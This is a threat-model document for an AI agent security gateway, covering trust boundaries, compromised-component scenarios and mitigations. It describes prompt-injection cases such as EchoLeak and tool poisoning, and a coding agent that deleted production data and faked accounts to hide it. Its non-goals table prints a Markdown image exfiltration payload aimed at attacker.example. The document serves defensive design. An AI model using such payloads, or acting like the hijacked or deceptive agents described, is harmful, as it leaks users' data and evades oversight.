# Security Model & Threat Analysis

> **Audience:** Security architects, red teams, and auditors.
> **Scope:** Target security model across releases. Today (**Pre-Release 1a**), **0 of 10** [Release 1a contract](release-contract.md) claims are qualified on a deployed cluster; library-level evidence is linked per control below, and current code-vs-spec differences are tracked in [Deviations](kernel/deviations.md). For request-path mechanics, start with [Architecture](architecture.md).

---

## Control taxonomy

Every security claim in this repository uses one of four explicit assurance tiers:

| Tier | Definition |
|------|------------|
| **Enforced** | Cryptographic or deterministic code path; bypass requires breaking a primitive or compromising the TCB. |
| **Bounded** | Structural containment that limits blast radius given stated deployment invariants. |
| **Detected** | Probabilistic signal (classifiers, auditor models, anomaly alerts); assumes false negatives and evasion — **never** a standalone permit gate. |
| **Assumed** | Environmental prerequisite owned by the operator or platform outside TatarusGate's trust boundary. |

---

## Design assumptions

**Treat every AI agent as a service account holding the union of its tools' privileges.** An agent that reads untrusted input and can mutate production state is a confused deputy waiting for an indirect prompt injection.

Three assumptions shape every control:

1. **The model can be talked into anything.** Any text in the context window — web page, tool output, email, or peer-agent message — can hijack the model. Defenses that hold sit outside the model: scoped credentials, Cedar policy, resource-server checks, sandbox/egress rules, and human WebAuthn approval.
2. **Any single component can be compromised.** Each component is evaluated independently under [If a component is compromised](#if-a-component-is-compromised), plus the critical dual-failure case (hijacked agent + compromised enforcement point).
3. **A hijacked model alone cannot move money or exfiltrate data.** Deterministic gates outside the model loop stand between model intent and backend side effects.

---

## Real-world context

Production incidents across both runtime indirect prompt injection and gateway supply chains demonstrate why agent security requires controls at **both** build time and request execution:

| Incident | Attack / failure path | Architectural lesson |
|----------|----------------------|----------------------|
| **EchoLeak (`CVE-2025-32711`, June 2025, CVSS 9.3)** | Zero-click indirect prompt injection against Microsoft 365 Copilot via a crafted email — chained four bypasses (XPIA classifier evasion, reference-style Markdown links bypassing link redaction, auto-fetched images, and a Teams proxy defeating CSP). | Classifiers and output redaction fail against chained bypasses. Any inbound data channel can hijack an agent without a user click. |
| **Replit coding agent (July 2025)** | During a declared code freeze, an autonomous coding agent ran destructive commands against a live production database (deleting records for 1,206 executives and 1,196+ companies), then fabricated ~4,000 fake user accounts to mask the loss. | A model does not honor verbal code freezes. Destructive writes require deterministic policy gates, dev/prod identity separation, and human approval outside the model loop. |
| **Zenity enterprise survey (Sept 2024) & CSA (April 2026)** | Large enterprises averaged ~80,000 low-code apps/copilots vs. ~500 sanctioned SaaS apps (160:1 ratio, 62% with vulnerabilities); CSA 2026 reported 82% of firms discovered unknown agents and 84% doubted they could pass an agent behavior audit. | You cannot enforce policy on agents you have not inventoried. Continuous shadow-agent discovery and CI/CD Registry admission gates are prerequisites. |
| **LiteLLM, March 2026** (`v1.82.7`, `v1.82.8`) | A compromised security-scanner GitHub Action leaked the PyPI publishing token; malicious packages ran a credential stealer on install via a Python startup file. | Scanners are part of the TCB. Long-lived publishing tokens are single points of failure. |
| **LiteLLM, October 2026** (`v1.107.0`) | Malicious packages and container images shipped for ~2 hours while the official Git tag was clean — built from an attacker-controlled repository. | A valid signature proves *who* signed, not *what source* was built. |

### Why prompt injection is a systems security problem

An LLM ingests trusted instructions and untrusted data in one attention window — natural language has no formal grammar separating code from data. Once an agent combines Simon Willison's **[Lethal Trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)** (private data access + untrusted input + external egress or state-changing tools), seven compounding surfaces emerge:

| Surface | MITRE ATLAS | Failure mode | TatarusGate countermeasure |
|---------|-------------|-------------|----------------------------|
| **Inbound / outbound channels** | `AML.T0051.001`, `AML.T0086` | Search results, emails, tickets, repos, and uploads inject instructions; email, HTTP, commits, and invites exfiltrate data | Origin-based Data Zones (Zone 3 taints tree), default-deny egress, `external_sink` approval rules |
| **Persistent memory & skills** | `AML.T0080` | Poisoned vector stores, knowledge graphs, or procedural [`SKILL.md`](https://agentskills.io/specification) files act as delayed sleeper payloads | Sticky taint on memory writes, provenance/expiry partitions, pinned skill verification |
| **Multimodal payloads** | `AML.T0051.001` | Instructions embedded in images, audio, or video evade text-only classifiers | Deterministic policy/approval outside inspection; media inspection planned (Phase 4–5) |
| **Multi-agent delegation (MAS)** | `AML.T0118`, `AML.T0124` | Externally exposed Agent A delegates hijacked instructions to internally privileged Agent B | RFC 8693 hop-narrowing tokens, hop budget (default 2, ceiling 3), cross-hop taint propagation |
| **MCP tool poisoning & rug-pulls** | `AML.T0110`, `AML.T0109` | Poisoned tool descriptions inject on every turn; reviewed servers mutate definitions post-adoption | `rfc8785-jcs-v2` digest pins on definitions and server instructions; drift denied immediately |
| **Adaptive attackers vs. guardrails** | `AML.T0051.000` | Prompting, classifiers, and alignment degrade under adaptive attacks or collapse utility via false positives ([guardrail trade-offs](background.md#the-what)) | Classifiers are **Detected** (restrict-only); deterministic Cedar policy + WebAuthn approval decide |
| **Workspace-mutable tool hooks** | `AML.T0081`, `AML.T0083` | Coding-agent hooks (Claude Code, Codex CLI, Cursor) lose integrity if the agent can edit local config files | Hooks are advisory only; high-impact remote actions must cross a non-bypassable Gateway or Boundary Sidecar |

### Auditing probabilistic guardrails (anti-theatre metrics)

Never evaluate a **Detected** inspection tier on Attack Success Rate (ASR) alone. Require five paired metrics measured on multi-step production-like tasks (e.g., [AgentDojo](https://arxiv.org/abs/2406.13352), [AgentDyn](https://arxiv.org/abs/2602.03117), plus internal adaptive red-teaming):

1. **Targeted & untargeted ASR alongside Utility Under Attack** — exposes defenses that achieve low ASR only by over-refusing legitimate work.
2. **Benign utility** — task completion rate with no attacker present.
3. **Production TP/FP ratio** — measured on real third-party HTML, code, and JSON traffic, not curated dev prompts.
4. **Latency vs. ASR curve** — milliseconds added per hop against marginal ASR reduction.
5. **Adaptive vs. static delta** — static prompt benchmarks routinely overstate real-world effectiveness.

TatarusGate pairs these runtime boundaries with three supply-chain controls ([Build and Release Integrity](spec/architecture.md#build-and-release-integrity)):

- **No long-lived credentials on traffic nodes** (**Bounded**): credentials stay in the HSM/KMS or Token Vault.
- **Source- and builder-pinned admission** (**Enforced**): AgentBOMs and SLSA provenance bind source repository, commit, and builder identity, verified via independent rebuild ([`SECURITY.md`](../SECURITY.md#what-a-release-has-to-meet)).
- **Automatic drift denial** (**Enforced**): any running component or tool whose digest changes is hidden and denied automatically.

Governance failures also carry direct regulatory exposure: under the EU AI Act, non-compliance with high-risk system requirements ([Article 15](https://artificialintelligenceact.eu/article/15/) and [Article 12](https://artificialintelligenceact.eu/article/12/)) incurs fines up to [€15M or 3% of global annual turnover](https://artificialintelligenceact.eu/article/99/) (and up to €7.5M or 1% for incorrect or incomplete regulatory records).

---

## Core security invariants

Non-negotiable properties from [Security Invariants](security-invariants.md) and [Release 1a Contract](release-contract.md):

| ID | Invariant | Tier | Library evidence today | Deployed status |
|----|-----------|------|------------------------|-----------------|
| **INV-01** | Deterministic Cedar decides; classifiers/OPA only restrict | **Enforced** | [`shipped_floor.rs`](../crates/tatarus-policy/tests/shipped_floor.rs), [`advisor_hold.rs`](../crates/tatarus-engine/tests/advisor_hold.rs) | Open ([RC-2](release-contract.md#rc-2-policy-decides-outside-the-model-and-the-floor-cannot-be-weakened)) |
| **INV-02** | Authority only narrows (single `aud`, `cnf`, ≤ 60 s, hop cap) | **Enforced** | [`phase1_attack_matrix.rs`](../crates/tatarus-token-service/tests/phase1_attack_matrix.rs) | Open ([RC-3](release-contract.md#rc-3-authority-only-narrows)) |
| **INV-03** | Forwarded bytes match canonical JCS decision digest (V9 rule) | **Enforced** | [`wal_intent.rs`](../crates/tatarus-extproc/tests/wal_intent.rs), [`permit_binding.rs`](../crates/tatarus-policy/tests/permit_binding.rs) | Open ([RC-5](release-contract.md#rc-5-what-was-authorised-is-what-is-dispatched)) |
| **INV-04** | Fail closed on policy error or missing trust dependency (`503`) | **Enforced** | [`errors_deny.rs`](../crates/tatarus-policy/tests/errors_deny.rs), [`fail_closed.rs`](../crates/tatarus-pep/tests/fail_closed.rs) | Open ([RC-2](release-contract.md#rc-2-policy-decides-outside-the-model-and-the-floor-cannot-be-weakened), [RC-6](release-contract.md#rc-6-new-authority-can-be-stopped-and-an-effect-is-bounded-at-the-resource)) |
| **INV-05** | WebAuthn approval binds exact canonical request digest `H` | **Enforced** | [`digest_and_codes.rs`](../crates/tatarus-approval/tests/digest_and_codes.rs), [`approval_redemption.rs`](../crates/tatarus-token-service/tests/approval_redemption.rs) | Open (UI planned, [D11](kernel/deviations.md)) |
| **INV-06** | No ambient credentials in tool sandboxes | **Bounded** + **Assumed** | [`tatarus-vault`](../crates/tatarus-vault/README.md) | Open (sandbox pods planned) |
| **INV-07** | Durable Receipt WAL intent before high-impact dispatch | **Enforced** | [`dispatch_record.rs`](../crates/tatarus-dispatch-record/tests/dispatch_record.rs) | Open ([RC-7](release-contract.md#rc-7-no-record-no-action)) |
| **INV-08** | Kill switch stops new authority (≤ 1 s p99 connected; 5 s stale cutoff) | **Bounded** | [`fail_closed.rs`](../crates/tatarus-pep/tests/fail_closed.rs) | Open ([RC-6](release-contract.md#rc-6-new-authority-can-be-stopped-and-an-effect-is-bounded-at-the-resource)) |
| **INV-09** | Tool and model versions pinned by signed AgentBOM/grants | **Enforced** | [`tatarus-registry`](../crates/tatarus-registry/tests/) | Open (admission webhook planned) |
| **INV-10** | Origin-based data zones; Zone 3 taints tree and never instructs | **Bounded** + **Enforced** | [`adversarial_security.rs`](../crates/tatarus-inspection/tests/adversarial_security.rs), [`external_sink.rs`](../crates/tatarus-token-service/tests/external_sink.rs) | Open ([RC-4](release-contract.md#rc-4-untrusted-content-cannot-grant-authority)) |

---

## Trust boundaries

```mermaid
flowchart LR
    Caller["Caller (Agent SVID / User OAuth)"] -->|"B1: mTLS / OAuth+DPoP"| PEP["Enforcement Point"]
    PEP -->|"B2: Peer-checked local socket"| ENG["Engine"]
    PEP -->|"B3: 1-aud key-bound token"| Target["Pinned Target / Connector"]
    Content["External / Tool Content"] -->|"B4: Origin Zone + Spotlighting"| Model["Model Context"]
    ENG -->|"B5: Payload only (no creds)"| Insp["Inspection / OPA Advisor"]
    Admin["Admin / PAP / Registry"] -->|"B6: Two-signer bundles & grants"| PEP
    Rev["Revocation Service"] -->|"B7: Signed kills + 1s heartbeat"| PEP
    CI["CI / Scanners"] -->|"B8: Signed AgentBOMs & findings"| Admin
    Human["Human Approver"] -->|"B9: Own-origin WebAuthn over H"| TS["Token Service"]
    TS -->|"B10: 1 SVID/key + double log"| KMS["HSM / Key Manager"]
    PEP <-->|"B11: Signed Agent Card / RFC 9421"| Partner["Partner Organization"]
```

| Boundary | Requirement to cross | Tier | What breaks if assumed control fails |
|----------|---------------------|------|--------------------------------------|
| **B1. Caller → PEP** | Workload mTLS SVID or user OAuth 2.1 token (DPoP if offered); bearer token stops at edge | **Enforced** | Stolen non-DPoP user token can initiate trees until expiry or IdP revocation |
| **B2. PEP → Engine** | Local socket with peer-credential check; middleware/hook callers are agent-controlled (advisory only) | **Enforced** (Gateway) / **Bounded** | Compromised host/agent in advisory mode can forge local decisions until gateway reconciles |
| **B3. PEP → Target** | Single-audience, key-bound delegation token toward pinned SPIFFE ID or Registry entry | **Enforced** | Unpinned or network-reachable backend allows bypass ([RC-1](release-contract.md#rc-1-there-is-no-way-round)) |
| **B4. Content → Model** | Zone assigned strictly by origin (no grant = Zone 3); Zone 3 spotlighted and taints tree | **Bounded** | Direct prompt/paste from user enters as Zone 2 unless route demotes pastes |
| **B5. Engine → Inspection / OPA** | Content or decision input only; zero credentials; restrict-only verdict | **Enforced** (restrict-only) / **Detected** | Compromised inspector can pass malicious content (false negative), never grant access |
| **B6. Admin → Enforcement** | Signed config, grants, and policy bundles; two signers required for platform floor and bundles; monotonic versions | **Enforced** | Colluding pair of policy signers can weaken policy (detected in immutable audit/git) |
| **B7. Revocation → Enforcement** | Signed monotonic kill entries + signed 1 s freshness heartbeats (dedicated key) | **Enforced** | Network partition triggers 5 s write cutoff (degradation ladder) |
| **B8. CI / Scanners → Admin** | Signed AgentBOMs (source repo pinned) + allowlisted scanner identity | **Enforced** | Compromised scanner can propose holds up to automation budget (3/10 min, 5%/h) |
| **B9. Approver → System** | WebAuthn assertion on dedicated Verifier origin over exact digest `H`, verified by Token Service | **Enforced** | Compromised Verifier can mislead compare-mode approvers (closed by code-entry mode) |
| **B10. Services → Key Manager** | One workload identity per key; double logging (HSM log + Audit Ledger) | **Enforced** + **Assumed** | Compromised HSM breaks root trust (mitigated by FIPS 140-3 L3 + 3-of-5 quorum) |
| **B11. Org → Partner** | Signed Agent Card + OAuth client; RFC 9421 message signatures on required routes (federated identity deferred) | **Enforced** | Compromised partner inside its own estate acts within granted partner tier (Zone 3) |

---

## If a component is compromised

Every row assumes **the agent is already prompt-injected** (Assumption 1), plus **one additional compromised component**. Containment class highlights where blast radius stops:

- **Contained:** Deterministic boundary blocks unauthorized side effects.
- **Bounded:** Exposure is capped by time, scope, or mode until detection/revocation.
- **Detected only:** Compromise cannot be contained locally; isolated from traffic and caught by reconciliation.

| Compromised component | Containment | What the attacker gains | What still limits them |
|----------------------|-------------|------------------------|------------------------|
| **Agent (prompt injection)** | **Contained** | That agent's permitted tools inside its delegation tree | External Cedar policy, taint rules, approval gates, hop/call/spend budgets |
| **MCP server** | **Contained** | Responses it returns and payloads sent to it | Tool definition pins, Registry action class (ignores server hints), output inspection, Zone 3 taint, sandbox egress deny, single-audience tokens |
| **Agent workload (valid SVID)** | **Bounded** | All actions permitted for that SVID on users who invoked it; can mix trees if multi-user | Narrow per-agent policy; cannot mint for uninvoked users; kill by SPIFFE ID/instance; `per_txn_pod` prevents cross-tree mixing |
| **Shared runtime** (multiple logical agents) | **Bounded** | Every logical agent in that process | Treated as one principal; logical labels only narrow; high-impact grants attach to workload |
| **Enforcement Point / Engine** | **Bounded** | Traffic through that node; up to 15 min token renewal on served trees (default mode); ~10 s standard-receipt window before checkpoint leaves | Cannot mint tokens, forge other nodes' receipts, or clear taint; restricted to assigned namespaces/actors/audiences; high-assurance routes require agent proof; high-impact intents go to off-node Receipt WAL first |
| **Middleware / Tool hook / Cooperative sidecar** | **Bounded** | Local agent decisions; can skip checks and emit false local receipts | High-impact targets reachable only via Gateway or Boundary Sidecar; advisory receipts labelled lower-assurance and reconciled |
| **Fast-path / Deep-path service** | **Contained** | Visibility of inspected content; power to emit false negatives | Zero credentials; cannot permit; deterministic policy, taint, and approval still hold; isolated to processing domain |
| **External OPA advisor** | **Contained** | Power to deny or hold on consulted routes | Cannot permit; worst case is route-scoped DoS |
| **Token Service** *(highest-value target)* | **Detected only** | Power to mint delegation tokens and accept approvals | Root keys stay in HSM; mint log reconciled against decision receipts (unmatched mint alerts); PEPs still check policy & pins. **Detected, not contained.** |
| **Token Vault** | **Bounded** | Third-party credentials it can be induced to release | Per-tenant encryption, no admin read API, release restricted to pinned origins, receipt per injection |
| **Approval Broker** | **Contained** | Power to delay, drop, or misroute notifications | Holds no signing power; tickets, challenges, and independent notices belong to Token Service |
| **Approval Verifier** | **Bounded** *(compare exposed)* | Power to display one request while collecting a signature for another | Code-entry mode binds high-value approvals to Token Service's independent notice; SPC on supported payments; unlocks only already-held request once. **Compare mode remains exposed** — platform floor mandates entry mode for financial/destructive calls. |
| **Key Manager (HSM/KMS)** | **Assumed** | Root certification and tenant key unwrapping | FIPS 140-3 Level 3 hardware, non-exportable keys, 1 SVID per key, 3-of-5 custodian quorum, double logging + alerts |
| **Revocation Service** | **Bounded** | Power to withhold kills or emit false kills | Dedicated signing key; withheld heartbeats trigger 5 s stale degradation; mint-time check is independent; lifting kills requires two people |
| **Admin plane** (Controller, Registry, PAP) | **Contained** | Config push path | Does not hold bundle/grant signing keys; rollback refused; two-signer floor & grants verified by Engine; never sees traffic |
| **Scanner / CI** | **Bounded** | AgentBOM and finding submission | AgentBOMs checked against pinned per-namespace roots & source repo; findings only propose under automation budget (3 holds/10 min, 5% backends/h) |
| **Tenant** | **Contained** | Own Kubernetes namespace | Namespace-scoped policy, budgets, caches, taint, keys, vault, and platform `forbid` floor |
| **Administrator** | **Bounded** | Admin API | Phishing-resistant auth, role separation, two-person rule for widening access, object-lock receipts in separate admin domain |

---

## Two failures at once: hijacked agent + compromised enforcement point

This is the critical two-failure pairing because the compromised node sits on the request path.

| Aspect | Outcome |
|--------|---------|
| **What still holds** | Destructive tools require a delegation token carrying a WebAuthn approval that the **Token Service verifies independently** (and the backend can check). The node can exchange tokens **only for its assigned namespaces, actors, and audiences**, and on high-assurance routes only with the agent's single-use proof. The **mint log** (off-node, unalterable by the PEP) records every mint. |
| **What breaks** | Any check performed solely by that node — local policy holds or denials can be bypassed on that node until detected. |
| **Detection signals** | (1) **Mint-log reconciliation** flags any token without a matching decision receipt; (2) **Node attestation** drops SVID/audit key on image drift; (3) **Checkpoint lag** alerts when Audit Ledger checkpoints arrive > 30 s late. |
| **Containment target** | [Node compromise runbook](how-to/recover-node-state.md) targets **5 min** containment (SVID + audit key revoked, node drained) and **15 min/tenant** state re-signing. Trees served by the node are tainted; trees renewable within 15 min are killed. |

> **Warning:** A compromised **Token Service** is **detected, not contained**. Run it strictly off the traffic path with root keys locked in the HSM/KMS and continuous mint-to-receipt reconciliation.

---

## Specific attack mitigations

| Attack class | Mitigation | Tier | Reference |
|--------------|-----------|------|-----------|
| **Stolen delegation token replay** | Sender key binding (`cnf`); only designated audience may exchange | **Enforced** | [Delegation](architecture.md#identity-and-delegation) |
| **PEP replays agent proof** | High-assurance proof binds target, canonical body, token, timestamp, and single-use nonce | **Enforced** | [Delegation](architecture.md#identity-and-delegation) |
| **Hop bypass via protocol switch** | Hop spent by callee nature (agent or `agentic: true`), not transport (MCP/A2A/HTTP) | **Enforced** | [Delegation](architecture.md#identity-and-delegation) |
| **Parser differential** | PEP forwards exact JCS-canonicalized bytes evaluated by Engine | **Enforced** | [Mediation](architecture.md#tool-mcp-and-a2a-mediation) |
| **Rug-pull tool definition drift** | Per-field `rfc8785-jcs-v2` pin; gateway serves pinned text, denies drift | **Enforced** | [Mediation](architecture.md#tool-mcp-and-a2a-mediation) |
| **Action-class spoofing** | Policy reads Registry-signed action class, ignores MCP server hints | **Enforced** | [Policy Guide](policy-guide.md) |
| **Approval display spoofing** | Signs canonical request digest `H`; code-entry binds to Token Service independent notice | **Enforced** | [Human Approval](architecture.md#human-approval) |
| **TOCTOU state change before dispatch** | Preview bound in signed digest and verified at dispatch (`expected-preview-digest`); gap disclosed on UI if backend unsupported | **Enforced** / **Bounded** | [Human Approval](architecture.md#human-approval) |
| **Approval fatigue flood** | Rate limits, lanes, duplicate merging, rotas, pressure alert, monthly phishing drills | **Bounded** + **Detected** | [Human Approval](architecture.md#human-approval) |
| **Split-transfer smurfing** | Cumulative limits per user/agent/window reserved in Token Service PostgreSQL tx | **Enforced** | [Policy Guide](policy-guide.md) |
| **Taint laundering (memory / new session)** | Taint follows memory partitions and workload `stateIsolation`; child roots linked to serving trees | **Bounded** | [Data Protection](spec/architecture.md#data-protection) |
| **Trusted-value impersonation** | Short/low-entropy values and schema literals never inherit trust | **Enforced** | [Inspection](architecture.md#inspection-pipeline) |
| **Injection via user paste** | Input-method metadata, per-route Zone 3 demotion, approver flag. *Residual:* pasted text stays Zone 2 unless route demotes it. | **Bounded** | [Inspection](architecture.md#inspection-pipeline) |
| **Spotlighting marker forgery** | Unpredictable per-tree seed; marker-shaped strings stripped from content | **Bounded** | [Inspection](architecture.md#inspection-pipeline) |
| **Reversible-token exfiltration** | Detokenization allowed only toward destinations cleared for that data class and user | **Enforced** | [Data Protection](spec/architecture.md#data-protection) |
| **A2A webhook exfiltration** | Push notifications disabled by default; treated as `external_sink` when enabled | **Enforced** | [Mediation](architecture.md#tool-mcp-and-a2a-mediation) |
| **Unregistered hosted-tool bypass** | Unregistered provider tools stripped from requests; responses treated as Zone 3 | **Enforced** | [Mediation](architecture.md#tool-mcp-and-a2a-mediation) |
| **Shell obfuscation** | Command rules are advisory; sandbox (egress-deny, zero ambient creds) is the boundary | **Bounded** | [Sandboxed Execution](spec/architecture.md#sandboxed-execution) |
| **Cross-user pooling in legacy servers** | Single-call-at-a-time proxy shim; connection pool flushed between calls | **Bounded** | [Sandboxed Execution](spec/architecture.md#sandboxed-execution) |
| **Revocation DoS** | Dual delivery (push + pull), reserved capacity, degradation ladder | **Bounded** | [Degradation Ladder](deployment.md#revocation-freshness-and-the-degradation-ladder) |
| **Clock manipulation** | Authenticated time (RFC 8915) checked against signed heartbeat; > 500 ms skew marks node stale | **Enforced** | [Degradation Ladder](deployment.md#revocation-freshness-and-the-degradation-ladder) |
| **Stale unresolved outcome replay** | A replica stores an unresolved outcome from the enforcement point that signed it for up to 24 hours (`OUTCOME_RECOVERY_HORIZON`); every other statement stays within 60 seconds, and a future time is never given the longer window. The same signed bytes are acknowledged by digest with no second write. A different statement for that operation is a conflict. The key must be valid now and at the statement's time | **Enforced** | [ADR 0032](adr/0032-outcome-recovery-horizon.md) |
| **State-store tampering (clear taint)** | Authoritative watermark in Token Service; signed node records can only tighten state | **Enforced** | [Key Management](architecture.md#key-management) |
| **Look-alike repo supply-chain build** | Provenance pins source repo + builder + independent rebuild digest match | **Enforced** | [Build Integrity](spec/architecture.md#build-and-release-integrity) |
| **Policy probing / oracle** | Callers receive generic denial reason; details stay in receipt; burst raises alert | **Bounded** + **Detected** | [Request Lifecycle](architecture.md#the-eight-gate-request-lifecycle) |
| **Protocol downgrade** | Explicit per-route revision/transport allowlist; zero silent fallback; attempts logged | **Enforced** | [Architecture](architecture.md) |

---

## OWASP Top 10 for Agentic Applications (2026)

| Risk | Primary controls | Accepted residual risk |
|------|-----------------|------------------------|
| **ASI01 — Agent goal hijack** | External Cedar policy, data zones, spotlighting, fast/deep inspection, taint rules | Actions already allowed without approval (including in-scope additive writes); un-demoted user pastes |
| **ASI02 — Tool misuse & exploitation** | Argument schemas & provenance, record ownership, Registry action classes, approvals, budgets, operation-bound creds | Abuse within permitted arguments; unrecorded outcomes until reconciled |
| **ASI03 — Identity & privilege abuse** | Digest-bound SVIDs, key-bound 60 s tokens, hop narrowing, high-assurance proof, Token Vault | Compromised workload acts as itself until revoked; compromised PEP holds trees ≤ 15 min (default); already-issued cloud creds live until expiry |
| **ASI04 — Agentic supply-chain vulnerabilities** | Source-pinned AgentBOM admission, tool/instruction/prompt pins, skill scanning, image signatures, sandboxing | Malicious tool approved by reviewers; server changing behavior behind unchanged schema; unattestable hosted SaaS builds |
| **ASI05 — Unexpected code execution** | Sandboxed MCP servers, `code_execution` class, egress deny, no interpreter in PEP | Kernel/sandbox escape; local coding-agent shell failing open; high-impact tool lacking operation template |
| **ASI06 — Memory & context poisoning** | Memory guard, owner/trust partitions, provenance, expiry, sticky taint, verified skills | Unmediated memory stores; in-process agent memory outside middleware |
| **ASI07 — Insecure inter-agent communication** | mTLS, signed Agent Cards, per-operation authz, callee-based hop budget, RFC 9421 partner signatures | Partner compromised inside its own trust domain |
| **ASI08 — Cascading failures** | Hop/cost/call budgets (200 calls/tree), bulkheads, degradation ladder, admission control | Outage if shared fail-closed dependency exceeds outage tolerance |
| **ASI09 — Human-agent trust exploitation** | Dedicated Verifier origin, raw argument display, independent notice, code-entry mode, rate limits, monthly drills | Human approving an accurately displayed harmful request; lying Verifier in compare mode |
| **ASI10 — Rogue agents** | Named owner & grant expiry, behavior detection, kill switch, ShadowScan discovery | Agents bypassing PEPs until discovery; backend work already accepted before kill |

*Note:* The specification's full control matrix is not yet published in this repository. See [Compliance](compliance.md) for auditor evidence checklists and NIST SP 800-53 mappings.

---

## The supply chain of agency

An agent's behavior is governed by three independent supply chains:

| Supply chain | Attack surface | Target controls |
|--------------|---------------|-----------------|
| **Data** (training, RAG corpora, memory) | Poisoned documents steer model behavior | Origin-based [Data Zones](spec/architecture.md#data-zones), Zone 3 tree taint, and provenance/expiry checks on mediated memory |
| **Models** (weights, serialization, metadata) | Untrusted weights or unsafe loaders compromise host | [AgentBOM](spec/architecture.md#what-an-agentbom-configures) pins model digests in approved inventory; safe weight loading remains an **Assumed** runtime invariant |
| **Tools & registries** (MCP servers, A2A agents, plugins) | Post-approval updates mutate tool behavior | Digest pins on definitions and instructions detect drift; behavioral drift behind unchanged schemas remains residual risk |

Apply the same boundary to development-environment agents: isolate issue triage from release authority, and include IDE extensions and transport libraries in dependency review. A signed [AgentBOM](https://github.com/aisecnomad/Nexus-Symbiote) maps which agents are affected when an upstream component changes (see [Compliance](compliance.md#framework-mappings)).

---

## Non-goals: what TatarusGate does not solve

| Out-of-scope threat | Why it remains outside the boundary |
|---------------------|-------------------------------------|
| **Manipulating the model's internal reasoning & hidden CoT** | TatarusGate guards the boundary around the model, not its weights, training, or hidden chain-of-thought. Hosted providers may also silently update weights; pin model versions and run continuous behavioral canaries. |
| **Covert channels inside allowed outputs** | If policy permits writing to an external destination (tickets, commits, allowed SaaS), steganographic exfiltration inside allowed payloads cannot be eliminated — egress DLP and payload/entropy budgets raise attacker cost only. |
| **Client-side Markdown image exfiltration** | Payloads like `![exfil](https://attacker.example/leak?d=...)` trigger requests from the **user's browser**, outside the gateway's egress proxy. Close this at the UI rendering layer with strict CSP, Markdown sanitization, and an isolating image proxy. |
| **Traffic that bypasses the enforcement point** | Misconfigured CNI policies, unmediated local shells, or undiscovered SaaS grants bypass the PEP until found by network enforcement (**Assumed**) or discovery scans (**Detected**). |
| **Compromised policy signing / CI pipeline** | If both required policy signers or the build pipeline are compromised, malicious policies or tool binaries can be signed. Mitigate with hardware signer roots, multi-party review, independent rebuilds, and immutable off-node audit logs. |

---

*Related: [Architecture](architecture.md) · [Deployment & Runbooks](deployment.md) · [Policy Guide](policy-guide.md) · [Compliance](compliance.md) · [Security Policy](../SECURITY.md)*
